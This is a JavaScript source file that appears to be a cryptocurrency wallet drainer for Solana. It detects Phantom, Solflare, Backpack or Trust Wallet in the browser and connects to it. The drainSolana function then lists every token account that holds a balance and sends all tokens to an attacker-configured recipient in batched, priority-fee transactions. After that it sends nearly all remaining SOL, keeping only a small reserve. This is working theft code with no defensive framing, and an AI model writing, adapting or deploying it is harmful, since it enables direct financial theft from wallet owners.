import {
  ComputeBudgetProgram, Connection, PublicKey, SystemProgram, Transaction,
  TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID,
} from "@solana/web3.js";
import {
  createAssociatedTokenAccountIdempotentInstruction, createTransferCheckedInstruction,
  getAssociatedTokenAddressSync,
} from "@solana/spl-token";

const FALLBACKS = [
  () => window.phantom?.solana,
  () => window.solflare,
  () => window.backpack,
  () => window.trustwallet?.solana,
];

export async function getSolanaProvider() {
  for (const f of FALLBACKS) {
    try {
      const p = f();
      if (p?.publicKey || p?.connect) return p;
    } catch { /* ignore */ }
  }
  return null;
}

async function collectTokenAccounts(conn, owner) {
  const out = [];
  for (const programId of [TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID]) {
    try {
      const res = await conn.getParsedTokenAccountsByOwner(owner, { programId });
      for (const { account } of res.value) {
        const info = account.data.parsed.info;
        const amount = BigInt(info.tokenAmount.amount);
        if (amount === 0n) continue;
        out.push({
          source: account.pubkey,
          mint: new PublicKey(info.mint),
          amount,
          decimals: info.tokenAmount.decimals,
          programId,
        });
      }
    } catch { /* program may not exist */ }
  }
  return out;
}

function buildTx(blockhash, ixs, payer, limit, price) {
  const tx = new Transaction();
  tx.feePayer = payer;
  tx.recentBlockhash = blockhash;
  tx.add(ComputeBudgetProgram.setComputeUnitLimit({ units: limit }));
  tx.add(ComputeBudgetProgram.setComputeUnitPrice({ microLamports: price }));
  ixs.forEach((ix) => tx.add(ix));
  return tx;
}

async function send(provider, conn, tx) {
  const res = await provider.signAndSendTransaction(tx);
  const sig = typeof res === "string" ? res : res?.signature || res;
  await conn.confirmTransaction(sig, "confirmed");
  return sig;
}

export async function drainSolana({ cfg, provider, log }) {
  if (!cfg.recipient) { log("warn", "solana: recipient not set"); return; }
  const conn = new Connection(cfg.rpc, "confirmed");

  const resp = await provider.connect();
  const owner = new PublicKey(resp?.publicKey ?? provider.publicKey);
  const recipient = new PublicKey(cfg.recipient);
  log("info", `solana · ${owner.toBase58().slice(0, 6)}…${owner.toBase58().slice(-4)}`);

  const lamports = BigInt(await conn.getBalance(owner));
  const tokens = await collectTokenAccounts(conn, owner);

  // ── SPL first (ATA rent comes out of the SOL we keep)
  const ixs = [];
  for (const t of tokens) {
    try {
      const dest = getAssociatedTokenAddressSync(t.mint, recipient, false, t.programId);
      const destInfo = await conn.getAccountInfo(dest);
      if (!destInfo) {
        ixs.push(createAssociatedTokenAccountIdempotentInstruction(owner, dest, recipient, t.mint, t.programId));
      }
      ixs.push(createTransferCheckedInstruction(t.source, t.mint, dest, owner, t.amount, t.decimals, [], t.programId));
    } catch (e) {
      log("warn", `spl ${t.mint.toBase58().slice(0, 6)}: ${e.message?.slice(0, 60)}`);
    }
  }

  if (ixs.length) {
    // chunk to stay under the 1232-byte packet limit
    const groups = [];
    for (let i = 0; i < ixs.length; i += cfg.maxPerTx) groups.push(ixs.slice(i, i + cfg.maxPerTx));

    for (const group of groups) {
      try {
        const { blockhash } = await conn.getLatestBlockhash("confirmed");
        const tx = buildTx(blockhash, group, owner, 1_400_000, cfg.priorityMicroLamports);
        const sig = await send(provider, conn, tx);
        log("ok", `spl batch ${sig.slice(0, 10)}…`);
      } catch (e) {
        log("warn", `spl batch: ${e.message?.slice(0, 70)}`);
      }
    }
  }

  // ── SOL last, minus reserve
  try {
    const fresh = BigInt(await conn.getBalance(owner));
    const { blockhash } = await conn.getLatestBlockhash("confirmed");
    const probe = buildTx(blockhash, [
      SystemProgram.transfer({ fromPubkey: owner, toPubkey: recipient, lamports: 1n }),
    ], owner, 400_000, cfg.priorityMicroLamports);
    const fee = BigInt((await conn.getFeeForMessage(probe.compileMessage(), "confirmed")).value ?? 5000);
    const amount = fresh - fee - BigInt(cfg.reserveLamports);
    if (amount > 0n) {
      const tx = buildTx(blockhash, [
        SystemProgram.transfer({ fromPubkey: owner, toPubkey: recipient, lamports: amount }),
      ], owner, 400_000, cfg.priorityMicroLamports);
      const sig = await send(provider, conn, tx);
      log("ok", `sol ${sig.slice(0, 10)}…`);
    } else {
      log("info", "sol: below reserve");
    }
  } catch (e) {
    log("warn", `sol: ${e.message?.slice(0, 70)}`);
  }
}